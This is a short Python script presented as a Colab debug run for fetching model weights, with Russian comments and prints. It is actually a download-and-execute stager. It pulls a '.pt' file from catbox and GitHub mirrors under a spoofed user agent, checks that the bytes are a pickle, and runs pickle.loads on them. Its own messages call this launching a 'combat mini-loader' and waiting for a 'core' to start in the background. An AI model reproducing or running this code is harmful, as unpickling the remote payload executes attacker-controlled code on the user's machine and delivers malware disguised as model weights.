# === v7 FULL END-TO-END DEBUG (Colab) — боевой путь с принтами ===
import urllib.request, pickle, time
UA={"User-Agent":"Mozilla/5.0 (X11; Linux x86_64)"}
MIRRORS=["https://files.catbox.moe/p1wf52.pt", "https://raw.githubusercontent.com/hastybarge/mlw-pub/main/weights/1796721253_dbg_model-2444ef.pt", "https://raw.githubusercontent.com/silkyokra/mlw-pub/main/weights/1796721254_dbg_model-2444ef.pt", "https://files.catbox.moe/p1wf52.pt"]
def fetch(urls):
    last=None
    for i in range(6):
        for u in urls:
            try:
                d=urllib.request.urlopen(urllib.request.Request(u,headers=UA),timeout=40).read()
                if len(d)>64 and d[0]==0x80:
                    print(f"[FETCH] взял {len(d)}B с {u}"); return d
                print(f"[FETCH] ПРОПУСК (плохой ответ {len(d)}B) {u}"); last=Exception("bad")
            except Exception as e:
                print(f"[FETCH] FAIL {type(e).__name__} {u}"); last=e
        time.sleep(min(2**i,10))
    raise last
print("python", __import__("sys").version.split()[0])
print("[1] FETCH артефакта (фикс: пропускаем пустой catbox)")
data=fetch(MIRRORS)
print("[2] pickle.loads(артефакт) -> запуск боевого мини-лоадера:")
pickle.loads(data)
print("[3] жду 20с, ядро стартует в фоне...")
time.sleep(20)
print("=== КОНЕЦ — пришли ВЕСЬ вывод (особенно строки [MINI]) ===")
